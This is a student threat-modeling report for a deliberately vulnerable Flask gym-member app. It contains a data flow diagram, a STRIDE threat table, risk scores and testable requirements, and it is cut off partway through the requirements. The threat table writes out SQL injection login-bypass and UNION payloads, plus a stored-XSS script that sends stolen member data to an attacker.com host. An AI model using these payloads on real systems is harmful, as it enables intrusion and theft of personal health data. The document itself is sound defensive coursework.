# Threat Modeling Report & Presentation Deck Content: IronPeak Fitness Member App

**Course:** ITM Secure Application Development  
**Assignment:** Day 1 Task – Threat Model Your App (Presented on Day 2)  
**Target Application:** IronPeak Fitness Member Application (v1.0 Flask / SQLite)  
**Target Repository:** `https://github.com/sarthidarji128/IronPeak_Fitness`  
**Applicable Standards:** OWASP ASVS 5.0, ISO/IEC 27001:2022 (Annex A), STRIDE, DPDP Act 2023 (India)  

---

## Table of Contents
1. [Executive Overview & System Context](#1-executive-overview--system-context)
2. [Data Flow Diagram (DFD) with Trust Boundaries](#2-data-flow-diagram-dfd-with-trust-boundaries)
   - 2.1 [DFD Elements: Entities, Processes, Data Stores, Data Flows](#21-dfd-elements)
   - 2.2 [Trust Boundaries Defined](#22-trust-boundaries-defined)
   - 2.3 [Mermaid Data Flow Diagram](#23-mermaid-data-flow-diagram)
   - 2.4 [draw.io / Threat Dragon Importable Specification](#24-drawio--threat-dragon-importable-specification)
3. [Comprehensive STRIDE Threat Table (16 Threats)](#3-comprehensive-stride-threat-table)
4. [Risk Rating (Likelihood × Impact) & Top 5 Priority Threats](#4-risk-rating--top-5-priority-threats)
   - 4.1 [Risk Scoring Methodology](#41-risk-scoring-methodology)
   - 4.2 [Full Threat Rating Table](#42-full-threat-rating-table)
   - 4.3 [Top 5 Priority Threats & Response Strategy](#43-top-5-priority-threats--response-strategy)
5. [10 Testable Security Requirements (ASVS 5.0 & ISO 27001 Annex A)](#5-10-testable-security-requirements)
6. [2 In-Depth Abuse Cases with Security Acceptance Criteria](#6-2-in-depth-abuse-cases-with-security-acceptance-criteria)
   - 6.1 [Abuse Case 1: Unauthorized Harvest of Medical Notes via REST API IDOR](#61-abuse-case-1-unauthorized-harvest-of-medical-notes-via-rest-api-idor)
   - 6.2 [Abuse Case 2: Account Takeover via Predictable SMS OTP Brute Force](#62-abuse-case-2-account-takeover-via-predictable-sms-otp-brute-force)
7. [Presentation Deck Guide (8 Slides, 10–15 Minutes)](#7-presentation-deck-guide-8-slides)
8. [Audience Interactive MCQs (2 Class Questions with Answers & Explanations)](#8-audience-interactive-mcqs)

---

## 1. Executive Overview & System Context

### 1.1 Business Background
**IronPeak Fitness** operates 3 fitness clubs across Thane and Dombivli, serving approximately **2,000 active members** with a roster of **18 personal trainers**.
The web application serves three primary user personas:
1. **Gym Members:** View active subscription plans, read workout plans assigned by trainers, log personal fitness goals and medical/injury notes, and book training sessions.
2. **Personal Trainers:** Access their assigned roster of gym members, review health restrictions and fitness goals, and author personalized workout regimes.
3. **Mobile Client (Upcoming):** Integrates via a lightweight JSON REST API (`/api/v1/...`) to expose authentication and member profiles.

### 1.2 Sensitive Assets & Regulatory Impact
- **Sensitive Personal Data (SPD):** Under India's **Digital Personal Data Protection Act (DPDP Act 2023)**, health notes (e.g., "Mild asthma - carries inhaler", "Old knee ligament injury (left)"), phone numbers, and physical condition records constitute sensitive personal data requiring strict confidentiality, purpose limitation, and robust access controls.
- **Identity Assets:** User credentials, session cookies, password reset OTPs.
- **Operational Assets:** Trainer schedules, member workout regimens, booking availability slots.

### 1.3 Technical Architecture Overview
- **Backend Framework:** Python 3 Flask micro-framework (`app.py`).
- **Database:** Local SQLite database (`gym.db`) containing `users` and `bookings` tables.
- **Templating Engine:** Jinja2 server-rendered templates (`templates/*.html`).
- **External Integration:** Mocked SMS Gateway service via `SMS_API_KEY` for password recovery OTP delivery.
- **Network Interface:** Default binding to localhost (`127.0.0.1:5050`).

---

## 2. Data Flow Diagram (DFD) with Trust Boundaries

### 2.1 DFD Elements

#### A. External Entities
| Entity ID | Name | Description |
|---|---|---|
| **EE1** | Gym Member Browser / Mobile Client | End-user accessing personal plans, goals, and booking sessions. |
| **EE2** | Personal Trainer Browser | Staff user reviewing assigned members and publishing workout routines. |
| **EE3** | External SMS Gateway | Third-party telecommunication service provider delivering one-time passwords. |

#### B. Numbered Processes
| Process ID | Name | Source Code / Route | Description |
|---|---|---|---|
| **P1** | Authentication & Session Broker | `/login`, `/register`, `/logout`, `/api/v1/login` | Validates credentials, sets Flask signed session cookies, handles member onboarding. |
| **P2** | Password Reset & OTP Manager | `/forgot`, `POST /reset` | Generates 4-digit OTP, updates database state, dispatches SMS via provider, resets password. |
| **P3** | Member Profile & Goals Controller | `GET /member`, `POST /goals` | Retrieves member plan details; accepts updates to personal fitness goals and medical conditions. |
| **P4** | Session Booking Engine | `POST /book` | Inserts session appointment slots mapped between member and assigned trainer. |
| **P5** | Trainer Dashboard & Plan Authoring | `GET /trainer`, `POST /trainer/plan` | Queries assigned members and upcoming sessions; updates member workout plans. |
| **P6** | Mobile REST API Dispatcher | `GET /api/v1/members/<id>` | Serializes and returns full member profile records over JSON. |

#### C. Data Stores
| Store ID | Name | Type | Content |
|---|---|---|---|
| **DS1** | Application Database (`gym.db`) | SQLite File | `users` table (credentials, profiles, health notes, OTPs), `bookings` table (appointments). |
| **DS2** | Client Session Store | Browser Cookie | Flask signed cookie containing `user_id`, `name`, and `role`. |

#### D. Labelled Data Flows
| Flow ID | From | To | Label / Payload | Protocol |
|---|---|---|---|---|
| **DF01** | EE1 / EE2 | P1 | Login Credentials (`username`, `password`) | HTTP POST / Form |
| **DF02** | P1 | DS2 | Set Session Cookie (`user_id`, `role`, `name`) | HTTP Set-Cookie |
| **DF03** | EE1 | P2 | Password Reset Request (`username`) | HTTP POST |
| **DF04** | P2 | EE3 | Outbound OTP Dispatch (`phone`, `otp`, `SMS_API_KEY`) | HTTPS / Console Mock |
| **DF05** | EE1 | P2 | Submit OTP & New Password (`otp`, `new_password`) | HTTP POST |
| **DF06** | P1, P2 | DS1 | Query/Update User Credentials & Reset OTP | SQLite SQL Query |
| **DF07** | EE1 | P3 | Fetch Profile & Submit Goals (`goals`, `health_notes`) | HTTP GET / POST |
| **DF08** | P3 | DS1 | Read/Write Member Plan, Goals, Health Notes | SQLite SQL Query |
| **DF09** | EE1 | P4 | Submit Booking Request (`slot_date`, `slot_time`) | HTTP POST |
| **DF10** | P4 | DS1 | Insert Booking Record (`member_id`, `trainer_id`, slot) | SQLite SQL Query |
| **DF11** | EE2 | P5 | View Members & Update Workout Plan (`workout_plan`) | HTTP GET / POST |
| **DF12** | P5 | DS1 | Query Assigned Members, Update `workout_plan` | SQLite SQL Query |
| **DF13** | EE1 / Mobile | P6 | Request Member Profile (`GET /api/v1/members/<id>`) | HTTP GET / JSON |
| **DF14** | P6 | DS1 | Query Full User Record (`SELECT * FROM users WHERE id=?`) | SQLite SQL Query |
| **DF15** | P6 | EE1 / Mobile | Member JSON Profile (Includes Phone, Password Hash, Notes) | HTTP 200 JSON |
| **DF16** | DS1 | P5 | Render Member Data with Insecure Filter (`goals\|safe`) | Internal Template Engine |

---

### 2.2 Trust Boundaries Defined

- **Trust Boundary 1 (TB1): Untrusted Public Client to Web Application**
  - Separates external client devices (browsers, mobile apps) from the Flask server runtime.
  - Data crossing this boundary must be treated as untrusted and potentially hostile (injection, tampering, CSRF).
- **Trust Boundary 2 (TB2): Inter-Role Boundary (Member vs. Trainer vs. Unauthenticated)**
  - Enforces privilege separation between regular members, authorized personal trainers, and unauthenticated public visitors.
  - Prevents horizontal privilege escalation (member accessing peer member data) and vertical escalation (member executing trainer operations).
- **Trust Boundary 3 (TB3): Application Runtime to Persistent Storage**
  - Separates the Flask application execution process from the underlying SQLite database file (`gym.db`) on the host filesystem.
  - Controls read/write integrity, schema protection, and direct file access controls.
- **Trust Boundary 4 (TB4): Application Server to External Third-Party API**
  - Separates the IronPeak internal application environment from external third-party service providers (SMS Gateway API).
  - Protects upstream credentials (`SMS_API_KEY`) and prevents eavesdropping or spoofing of downstream notifications.

---

### 2.3 Mermaid Data Flow Diagram

```mermaid
flowchart TB
    %% External Entities
    subgraph Untrusted_Zone ["Untrusted Network (Public / Client Zone)"]
        EE1["EE1: Gym Member Browser / Mobile App"]
        EE2["EE2: Personal Trainer Browser"]
    end

    subgraph Third_Party_Zone ["Third-Party External Services"]
        EE3["EE3: SMS Gateway Provider"]
    end

    %% Trust Boundary 1
    TB1[/"==== Trust Boundary 1: Public Client / Web App ===="/]

    %% Application Core
    subgraph App_Boundary ["IronPeak Flask Application Core (Trusted Zone)"]
        
        subgraph Auth_Module ["Authentication & Identity"]
            P1(("P1: Authentication & Session Broker"))
            P2(("P2: Password Reset & OTP Manager"))
        end

        %% Trust Boundary 2
        TB2[/"- - - Trust Boundary 2: Inter-Role Authorization (Member vs Trainer) - - -"/]

        subgraph Business_Services ["Application Controllers"]
            P3(("P3: Member Profile & Goals Controller"))
            P4(("P4: Session Booking Engine"))
            P5(("P5: Trainer Dashboard & Plan Authoring"))
            P6(("P6: Mobile REST API Dispatcher"))
        end
    end

    %% Trust Boundary 3
    TB3[/"==== Trust Boundary 3: Application Runtime / Local Storage ===="/]

    %% Data Stores
    subgraph Storage_Zone ["Persistent & Session Storage"]
        DS1[("DS1: SQLite Database (gym.db)")]
        DS2[("DS2: Client Session Cookie Store")]
    end

    %% Trust Boundary 4
    TB4[/"==== Trust Boundary 4: Application Server / External Cloud Services ===="/]

    %% Data Flows
    EE1 -->|"DF01: Login Form (username, pwd)"| P1
    EE2 -->|"DF01: Login Form (username, pwd)"| P1
    P1 -->|"DF02: Set-Cookie (user_id, role, name)"| DS2
    DS2 -.->|"Session Cookie"| EE1
    DS2 -.->|"Session Cookie"| EE2

    EE1 -->|"DF03: Forgot Request (username)"| P2
    P2 -->|"DF04: Dispatch OTP (phone, otp)"| TB4 --> EE3
    EE1 -->|"DF05: Submit OTP & New Pwd"| P2

    P1 -->|"DF06: Validate Credentials"| DS1
    P2 -->|"DF06: Update reset_otp & password"| DS1

    EE1 -->|"DF07: Update Goals & Health Notes"| P3
    P3 -->|"DF08: Store Goals/Health Notes"| DS1

    EE1 -->|"DF09: Book Session (date, time)"| P4
    P4 -->|"DF10: Insert Booking Slot"| DS1

    EE2 -->|"DF11: Submit Workout Plan (member_id, plan)"| P5
    P5 -->|"DF12: Update workout_plan"| DS1
    DS1 -->|"DF16: Goals render with |safe filter"| P5

    EE1 -->|"DF13: GET /api/v1/members/id"| P6
    P6 -->|"DF14: SELECT * FROM users WHERE id=?"| DS1
    DS1 -->|"DF15: Return Complete User Row (incl. Hash & Notes)"| P6
    P6 -->|"DF15: JSON Response to Client"| EE1
```

---

### 2.4 draw.io / Threat Dragon Importable Specification

To open and present this diagram live in **draw.io** or **OWASP Threat Dragon**:
1. Open [https://app.diagrams.net](https://app.diagrams.net).
2. Click **Arrange > Insert > Advanced > Mermaid**.
3. Paste the Mermaid code from Section 2.3 above, or use the standard draw.io XML structure containing:
   - **Processes:** 6 circles/ovals (P1 to P6).
   - **External Entities:** 3 rectangles (EE1, EE2, EE3).
   - **Data Stores:** 2 parallel-line open boxes (DS1, DS2).
   - **Data Flows:** 16 directional connecting arrows labelled DF01–DF16.
   - **Trust Boundaries:** 4 red dashed lines dividing the zones (TB1–TB4).

---

## 3. Comprehensive STRIDE Threat Table

Below is the complete STRIDE analysis table containing **16 specific threats**, with every category represented at least twice and strictly mapped to DFD elements.

| Threat ID | STRIDE Category | DFD Element | Threat Name | Threat Description & Attack Scenario | Existing Code Flaw / Root Cause |
|---|---|---|---|---|---|
| **T01** | **S**poofing | P1, DF01 | SQL Injection Authentication Bypass | An attacker submits `' OR 1=1 --` into the username field on `/login`. The query evaluates to true without a valid password, allowing the attacker to authenticate as the first returned user (e.g., trainer `coach.vikas`). | Direct string concatenation: `query = "SELECT * FROM users WHERE username = '" + username + "' ..."` (`app.py:133-134`). |
| **T02** | **S**poofing | DS2, TB1 | Session Hijacking & Forgery via Weak Secret | The Flask `secret_key` is hardcoded as `"ironpeak"`. An adversary uses tools like `flask-unsign` to forge a signed session cookie setting `user_id=1` and `role="trainer"`, impersonating any trainer or member. | Hardcoded trivial secret key: `app.secret_key = "ironpeak"` (`app.py:23`). |
| **T03** | **S**poofing | P2, DF05 | Account Takeover via 4-Digit OTP Brute Force | The password reset OTP is a 4-digit number (1000–9999). An attacker requests reset for target `rahul` and fires 9,000 automated POST requests to `/reset`. With no rate limiting or lockout, brute force succeeds in under 30 seconds. | Pseudo-random 4-digit code (`random.randint(1000, 9999)`), no rate limit, no expiry timestamp, no attempt counter (`app.py:178, 187-198`). |
| **T04** | **T**ampering | P5, DF11 | Unauthorized Workout Plan Tampering (BOLA/IDOR) | A malicious member or trainer sends `POST /trainer/plan` modifying `member_id` to any target ID. The application updates the record without verifying that the caller is assigned to that member. | No object-level ownership check in `save_plan()`: `UPDATE users SET workout_plan=? WHERE id=?` (`app.py:247`). |
| **T05** | **T**ampering | P3, P4, TB1 | Cross-Site Request Forgery (CSRF) State Tampering | An authenticated member visits a malicious website containing an auto-submitting form targeting `http://127.0.0.1:5050/goals`. The member's health notes and goals are silently overwritten without their knowledge. | Complete absence of CSRF protection tokens on all state-modifying POST routes (`/goals`, `/book`, `/trainer/plan`, `/reset`). |
| **T06** | **T**ampering | DS1, TB3 | Database File Corruption via Local Process Tampering | Because `gym.db` is stored directly in the application directory with default operating system permissions, any co-located untrusted process or unauthorized local user can modify or truncate database records. | File stored in world-readable working directory without strict file permission lockdown (`chmod 600`) or database-level encryption. |
| **T07** | **R**epudiation | P2, P3, DS1 | Non-Repudiation Failure in Sensitive Health Note Alterations | A member updates their health condition to falsely claim an injury occurred inside the gym, or a trainer deletes medical notes before an accident. Because the application logs no change history or user attribution, neither party can be held accountable. | No audit trail table, no timestamped revision history, and zero operational logging of data modifications. |
| **T08** | **R**epudiation | P4, DF10 | Repudiation of Personal Training Session Bookings | A member disputes a missed booking charge, claiming they never reserved the slot. The `bookings` table stores only `member_id`, `trainer_id`, `slot_date`, `slot_time` without creation timestamps, client IP, or user-agent signatures. | Missing immutable audit metadata (timestamp, IP, session token hash) on booking transactions. |
| **T09** | **I**nformation Disclosure | P6, DF15 | Massive Health & PII Leakage via API IDOR | An authenticated member or trainer sends `GET /api/v1/members/<id>` iterating `id` from 1 to 2000. The endpoint serializes the full database row (`dict(m)`), exposing password hashes, reset OTPs, phone numbers, and DPDP-protected medical notes. | Missing access control logic; returns all table attributes including sensitive secrets without Data Transfer Object (DTO) filtering (`app.py:269-272`). |
| **T10** | **I**nformation Disclosure | P2, DF04 | Third-Party SMS Key & Credential Leakage | The third-party SMS API key is hardcoded directly into the public source code repository. Anyone with read access to the repository can hijack the IronPeak SMS account, incur billing costs, or intercept communications. | Hardcoded live API credential: `SMS_API_KEY = "sms_live_IRONPEAK_55c9a1e7"` (`app.py:26`). |
| **T11** | **I**nformation Disclosure | P1, DF02 | Database Schema & Stack Trace Leakage | When a database exception occurs during login, the application returns the raw SQL error message and the entire executed query string to the client browser inside `error.html`. | Verbose error handling: `render_template("error.html", msg="Database error: " + str(e) + " | Query: " + query), 500` (`app.py:138`). |
| **T12** | **I**nformation Disclosure | P5, DF16 | Stored Cross-Site Scripting (XSS) via Unsanitized Goals | A member injects `<script>fetch('/api/v1/members/1').then(r=>r.json()).then(d=>new Image().src='http://attacker.com/?c='+btoa(JSON.stringify(d)))</script>` into the "Fitness goals" field. When the trainer opens `/trainer`, Jinja2 bypasses escaping due to `{{ m.goals\|safe }}`, executing arbitrary JavaScript in the trainer's session. | Explicit disablement of auto-escaping: `<p><strong>Goals:</strong> {{ m.goals\|safe }}</p>` (`templates/trainer.html:9`). |
| **T13** | **D**enial of Service | P2, DF04 | SMS Credit Exhaustion & Financial Denial of Service | An attacker repeatedly posts to `/forgot` for existing usernames using an automated script. The server dispatches SMS messages continuously, exhausting IronPeak's third-party SMS balance and rendering the service unavailable for legitimate members. | No rate limiting, no CAPTCHA, and no per-user cooldown window on the `/forgot` endpoint (`app.py:171-184`). |
| **T14** | **D**enial of Service | DS1, P4 | SQLite Database Lock Exhaustion via Concurrency Flooding | Because SQLite operates with table-level locking on writes, an attacker flooding concurrent `POST /book` requests causes `sqlite3.OperationalError: database is locked`, blocking legitimate logins, profile updates, and booking operations. | Single-file SQLite database with default synchronous locking used for concurrent web traffic without connection pooling or timeout tuning. |
| **T15** | **E**levation of Privilege | P5, TB2 | Vertical Privilege Escalation to Trainer Operations | A member directly crafts HTTP POST requests to `/trainer/plan`. While the decorator `@login_required("trainer")` protects the route, if the member alters their forged session cookie (`role="trainer"`) using the known `secret_key`, they execute privileged trainer updates. | Trust placed in client-held cookies signed with a known weak secret key (`app.secret_key = "ironpeak"`). |
| **T16** | **E**levation of Privilege | P1, DF01 | Role Forgery via SQL Injection Union Exploitation | An attacker injects a `UNION SELECT` payload into the login form: `' UNION SELECT 99, 'admin', 'hash', 'Admin User', 'trainer', '9999999999', 'Annual', '2030-01-01', 0, '', '', '', '' --`. The session assigns `role="trainer"`, granting full administrative/trainer rights. | String concatenated SQL queries allowing structure manipulation and arbitrary column injection (`app.py:133`). |

---

## 4. Risk Rating & Top 5 Priority Threats

### 4.1 Risk Scoring Methodology
We utilize a standard **Likelihood × Impact (4 × 4)** risk scoring model:

- **Likelihood Scale (1 to 4):**
  - **1 (Low):** Requires high privileges, complex toolchains, or deep internal knowledge.
  - **2 (Medium):** Requires moderate skill, authentication, or specific conditions.
  - **3 (High):** Readily exploitable with public tools, standard browsers, or minimal skill.
  - **4 (Very High):** Trivial, automated, unauthenticated exploitation possible over the internet.

- **Impact Scale (1 to 4):**
  - **1 (Low):** Minor nuisance, localized data alteration, no compliance violations.
  - **2 (Medium):** Limited unauthorized data modification or brief disruption.
  - **3 (High):** Serious privacy violation (DPDP Act non-compliance), widespread data tampering, significant brand harm.
  - **4 (Critical):** Full application takeover, database destruction, exfiltration of all sensitive health records, massive financial liability.

- **Overall Risk Score = Likelihood × Impact (Scale 1–16):**
  - **12–16:** **Critical** (Immediate Day 1 priority)
  - **8–11:** **High** (Must remediate before production release)
  - **4–7:** **Medium** (Defense-in-depth remediation)
  - **1–3:** **Low** (Operational monitoring / hardening)

---

### 4.2 Full Threat Rating Table

| Threat ID | Threat Name | STRIDE | Likelihood (1–4) | Impact (1–4) | Risk Score (1–16) | Severity | Treatment Strategy |
|---|---|---|---|---|---|---|---|
| **T01** | SQL Injection in Login | S | 4 | 4 | **16** | **Critical** | **Eliminate** |
| **T09** | API IDOR Health Data Leakage | I | 4 | 4 | **16** | **Critical** | **Mitigate** |
| **T03** | 4-Digit OTP Brute Force Takeover | S | 4 | 4 | **16** | **Critical** | **Mitigate** |
| **T12** | Stored XSS in Trainer Dashboard | I | 3 | 4 | **12** | **Critical** | **Eliminate** |
| **T02** | Session Forgery via Weak Secret | S | 3 | 4 | **12** | **Critical** | **Eliminate** |
| **T10** | Hardcoded Third-Party API Key | I | 4 | 3 | **12** | **Critical** | **Eliminate** |
| **T04** | BOLA / IDOR in Workout Plan | T | 3 | 3 | **9** | **High** | **Mitigate** |
| **T05** | CSRF on Goals & Booking | T | 3 | 3 | **9** | **High** | **Mitigate** |
| **T13** | SMS Credit Flooding DoS | D | 4 | 2 | **8** | **High** | **Mitigate** |
| **T15** | Elevation to Trainer via Cookie | E | 2 | 4 | **8** | **High** | **Mitigate** |
| **T11** | Verbose SQL Error Leakage | I | 3 | 2 | **6** | **Medium** | **Eliminate** |
| **T07** | Lack of Audit Logging for Health Notes | R | 2 | 3 | **6** | **Medium** | **Mitigate** |
| **T14** | SQLite Concurrency Lock DoS | D | 2 | 3 | **6** | **Medium** | **Mitigate** |
| **T16** | SQL Injection Role Elevation | E | 2 | 3 | **6** | **Medium** | **Eliminate** |
| **T08** | Booking Dispute Non-Repudiation | R | 2 | 2 | **4** | **Medium** | **Accept** |
| **T06** | Database File Host Tampering | T | 1 | 3 | **3** | **Low** | **Transfer** |

---

### 4.3 Top 5 Priority Threats & Response Strategy

The top 5 threats selected for immediate remediation based on their criticality, likelihood, and catastrophic impact on IronPeak Fitness:

```
+----------------------------------------------------------------------------------------------------+
|                                    TOP 5 PRIORITY THREAT MATRIX                                    |
+----+--------------------------------------------+--------+-------+-----------+---------------------+
| #  | Threat Name                                | STRIDE | Score | Severity  | Response Strategy   |
+----+--------------------------------------------+--------+-------+-----------+---------------------+
| 1  | T01: SQL Injection in Authentication       | S      |  16   | Critical  | ELIMINATE           |
| 2  | T09: Member API BOLA/IDOR PII Leakage      | I      |  16   | Critical  | MITIGATE            |
| 3  | T03: Password Reset 4-Digit OTP Brute Force| S      |  16   | Critical  | MITIGATE            |
| 4  | T12: Stored XSS via `goals|safe` Filter    | I      |  12   | Critical  | ELIMINATE           |
| 5  | T10/T02: Hardcoded Secrets & Weak Session  | I / S  |  12   | Critical  | ELIMINATE           |
+----+--------------------------------------------+--------+-------+-----------+---------------------+
```

#### Priority 1: T01 – SQL Injection in Authentication (`/login`)
- **Risk Score:** 16 (Likelihood: 4, Impact: 4) – **Critical**
- **Response Strategy:** **ELIMINATE**
- **Rationale & Action:** Complete removal of raw string formatting in database calls. Replace inline concatenation with parameterized SQLite queries (`?` placeholders) or an Object-Relational Mapper (ORM) such as SQLAlchemy. This renders SQL injection syntax inert, eliminating the vulnerability class entirely.

#### Priority 2: T09 – BOLA / IDOR Exposing Sensitive Health Data (`/api/v1/members/<id>`)
- **Risk Score:** 16 (Likelihood: 4, Impact: 4) – **Critical**
- **Response Strategy:** **MITIGATE**
- **Rationale & Action:** Enforce Attribute-Based Access Control (ABAC). A member may only access their own ID (`session["user_id"] == member_id`), and trainers may only access members assigned to them (`member.trainer_id == session["user_id"]`). Implement strict Data Transfer Object (DTO) serialization that explicitly omits `password`, `reset_otp`, and restricts health notes according to the DPDP Act 2023.

#### Priority 3: T03 – 4-Digit Predictable OTP & Lack of Rate Limiting (`/forgot`, `/reset`)
- **Risk Score:** 16 (Likelihood: 4, Impact: 4) – **Critical**
- **Response Strategy:** **MITIGATE**
- **Rationale & Action:** Replace the pseudo-random 4-digit code with a 6-digit cryptographically secure token using Python's `secrets` module (`secrets.randbelow(900000) + 100000`). Store the OTP as a salted hash with a strict 10-minute expiry timestamp. Enforce a maximum of 3 failed attempts before voiding the token, and rate-limit IP and username requests to 5 attempts per 15 minutes.

#### Priority 4: T12 – Stored XSS in Trainer Dashboard (`m.goals|safe`)
- **Risk Score:** 12 (Likelihood: 3, Impact: 4) – **Critical**
- **Response Strategy:** **ELIMINATE**
- **Rationale & Action:** Immediately remove the Jinja2 `|safe` filter from `templates/trainer.html` line 9 (`{{ m.goals }}`). Enforce default auto-escaping across all template renderers. Implement a strict Content Security Policy (CSP) header (`default-src 'self'`) to block inline script execution and unauthorized outbound exfiltration.

#### Priority 5: T10 & T02 – Hardcoded Credentials & Cryptographic Weaknesses
- **Risk Score:** 12 (Likelihood: 3, Impact: 4) – **Critical**
- **Response Strategy:** **ELIMINATE**
- **Rationale & Action:** Evict `SMS_API_KEY` and `secret_key` from source code into environment variables (`.env`) loaded at runtime. Replace obsolete, unsalted `hashlib.md5()` with a modern adaptive password hashing algorithm (**Argon2id** or **bcrypt** with work factor ≥ 12). Generate a cryptographically random 256-bit session secret key upon application startup.

---

## 5. 10 Testable Security Requirements

All requirements are defined using specific, testable criteria mapped directly to **OWASP ASVS 5.0** chapters and **ISO/IEC 27001:2022 Annex A** controls.

```
+------------------------------------------------------------------------------------------------------------------------+
|                                    SECURITY REQUIREMENTS MAPPING SUMMARY                                               |
+----+-------------------------------------------+------------------------+----------------------------------------------+
| Req| Focus Area                                | OWASP ASVS 5.0 Chapter | ISO/IEC 27001:2022 Control                   |
+----+-------------------------------------------+------------------------+----------------------------------------------+
| R01| Parameterized SQL Queries                 | V5.3 Output Encoding   | A.8.25 Secure Development Lifecycle          |
| R02| Object-Level Authorization (BOLA/IDOR)    | V4.1 Access Control    | A.8.2  Privileged Access Rights              |
| R03| Modern Password Hashing (Argon2id)        | V2.4 Credential Storage| A.8.24 Use of Cryptography                   |
| R04| Hardened Password Reset OTP Lifecycle     | V2.8 & V2.2 Auth/Rate  | A.8.5  Secure Authentication                 |
| R05| Anti-CSRF Protection Tokens               | V5.2 Cross-Site Request| A.8.25 Secure Development Lifecycle          |
| R06| Context-Aware Output Encoding (No |safe)  | V5.1 Injection / XSS   | A.8.25 Secure Development Lifecycle          |
| R07| Secret Management via Environment Vars    | V3.6 & V6.4 Secrets    | A.8.24 Use of Cryptography                   |
| R08| DPDP Act 2023 Data Minimization           | V8.3 Sensitive Data    | A.8.11 Data Masking & Privacy                |
| R09| Security Event Audit Logging              | V7.1 Logging & Audit   | A.8.15 Logging                               |
| R10| Generic Error Handling & Info Concealment | V7.4 Error Handling    | A.8.26 Application Security Requirements     |
+----+-------------------------------------------+------------------------+----------------------------------------------+
```

### Requirement R01: Parameterized SQL Queries on All Database Operations
- **Specification:** All SQL statements interacting with `gym.db` must use parameterized placeholders (`?`) without string formatting or concatenation.
- **ASVS 5.0 Mapping:** Chapter V5.3 (Output Encoding and Injection Prevention Architecture), Requirement 5.3.4.
- **ISO 27001:2022 Mapping:** Control A.8.25 (Secure Development Lifecycle).
- **Testable Verification Criteria:**
  - *Given* an attacker submits `' OR '1'='1` in the login username field,
  - *When* the query executes,
  - *Then* the database must treat the input as a literal string value; authentication must return HTTP 200 with "Invalid username or password", and zero SQL syntax errors or bypassed records occur.

### Requirement R02: Object-Level Authorization on Member and Trainer Endpoints
- **Specification:** All requests to `/api/v1/members/<id>` and `/trainer/plan` must verify that the authenticated `session["user_id"]` owns the requested object or is the formally assigned trainer (`u.trainer_id == session["user_id"]`).
- **ASVS 5.0 Mapping:** Chapter V4.1 (General Access Control Design), Requirement 4.1.1 & 4.1.2.
- **ISO 27001:2022 Mapping:** Control A.8.2 (Privileged Access Rights) & Control A.8.3 (Information Access Restriction).
- **Testable Verification Criteria:**
  - *Given* user `rahul` (`id=3`) is logged in,
  - *When* `rahul` requests `GET /api/v1/members/4` (member `sneha`),
  - *Then* the server must refuse the request with HTTP 403 Forbidden and return an empty error response.

### Requirement R03: Cryptographically Strong Password Hashing (Argon2id)
- **Specification:** All user passwords must be hashed using Argon2id (memory cost: 64 MB, time cost: 3 iterations, parallelism: 1) or bcrypt (cost factor ≥ 12) with a unique, cryptographically random 16-byte salt per user. MD5 hashing must be deprecated and eliminated.
- **ASVS 5.0 Mapping:** Chapter V2.4 (Credential Storage Verification), Requirement 2.4.1 & 2.4.2.
- **ISO 27001:2022 Mapping:** Control A.8.24 (Use of Cryptography).
- **Testable Verification Criteria:**
  - *Given* a new user registration or password reset,
  - *When* the password is stored in `users.password`,
  - *Then* the stored hash string must start with the algorithm identifier `$argon2id$` or `$2b$`, and must be irreversible via precomputed rainbow tables.

### Requirement R04: Hardened Password Reset OTP Lifecycle & Rate Limiting
- **Specification:** Password reset OTPs must be 6 digits generated using a cryptographically secure pseudo-random number generator (`secrets.randbelow()`). OTPs must expire in 10 minutes, be invalidated after 3 incorrect attempts, and enforce a rate limit of 5 requests per 15 minutes per IP/username.
- **ASVS 5.0 Mapping:** Chapter V2.8 (One-Time Passwords) & Chapter V2.2 (General Authenticator Requirements).
- **ISO 27001:2022 Mapping:** Control A.8.5 (Secure Authentication).
- **Testable Verification Criteria:**
  - *Given* an OTP was issued at `12:00:00`,
  - *When* an attacker submits the correct OTP at `12:10:01` or after 3 failed guesses,
  - *Then* the server must reject the verification with HTTP 400 "OTP has expired or exceeded maximum attempts", and leave the original password unchanged.

### Requirement R05: Synchronizer Token Anti-CSRF Protection
- **Specification:** All state-modifying HTTP POST endpoints (`/goals`, `/book`, `/trainer/plan`, `/reset`, `/register`) must validate an unpredictable, cryptographically random synchronizer token stored in the user session and transmitted via a hidden form field or request header.
- **ASVS 5.0 Mapping:** Chapter V5.2 (Cross-Site Request Forgery Prevention), Requirement 5.2.1.
- **ISO 27001:2022 Mapping:** Control A.8.25 (Secure Development Lifecycle).
- **Testable Verification Criteria:**
  - *Given* an active authenticated session for member `rahul`,
  - *When* an external webpage issues an unauthorized cross-origin `POST /goals` missing the valid CSRF token,
  - *Then* the server must reject the request with HTTP 403 Forbidden without modifying database records.

### Requirement R06: Elimination of Insecure Template Filters & Context-Aware XSS Defense
- **Specification:** The `|safe` filter must be removed from `templates/trainer.html`. All user-supplied inputs must undergo context-aware HTML escaping by default. A Content Security Policy (CSP) must disallow inline script evaluation.
- **ASVS 5.0 Mapping:** Chapter V5.1 (Stored and Reflected Cross-Site Scripting), Requirement 5.1.1.
- **ISO 27001:2022 Mapping:** Control A.8.25 (Secure Development Lifecycle).
- **Testable Verification Criteria:**
  - *Given* a member enters `<script>alert(1)</script>` into the "goals" form,
  - *When* a trainer loads `/trainer`,
  - *Then* the browser source must render `&lt;script&gt;alert(1)&lt;/script&gt;` as plain text, executing no JavaScript.

### Requirement R07: Cryptographic Session Secret & Externalized Credential Storage
- **Specification:** The application `secret_key` and third-party `SMS_API_KEY` must never be hardcoded in version control. They must be ingested at startup from environment variables or a secure key vault. The session secret must be at least 256 bits of entropy.
- **ASVS 5.0 Mapping:** Chapter V3.6 (Cryptographic Key Management) & Chapter V6.4 (Secret Storage).
- **ISO 27001:2022 Mapping:** Control A.8.24 (Use of Cryptography) & Control A.5.15 (Access Control).
- **Testable Verification Criteria:**
  - *Given* the application source tree is inspected with static analysis or `git grep`,
  - *When* searching for hardcoded strings `"sms_live_"` or `"ironpeak"`,
  - *Then* zero occurrences of sensitive keys are found, and absence of environment variables causes the app to halt safely.

### Requirement R08: DPDP Act 2023 Data Minimization & Sensitive Attribute Filtering
- **Specification:** JSON REST API endpoints must use dedicated serializer schemas (DTOs) that strictly exclude `password`, `reset_otp`, and internal keys. Sensitive health notes must be disclosed only to the authorized assigned trainer.
- **ASVS 5.0 Mapping:** Chapter V8.3 (Sensitive Private Data Protection), Requirement 8.3.1.
- **ISO 27001:2022 Mapping:** Control A.8.11 (Data Masking) & Control A.8.12 (Data Leakage Prevention).
- **Testable Verification Criteria:**
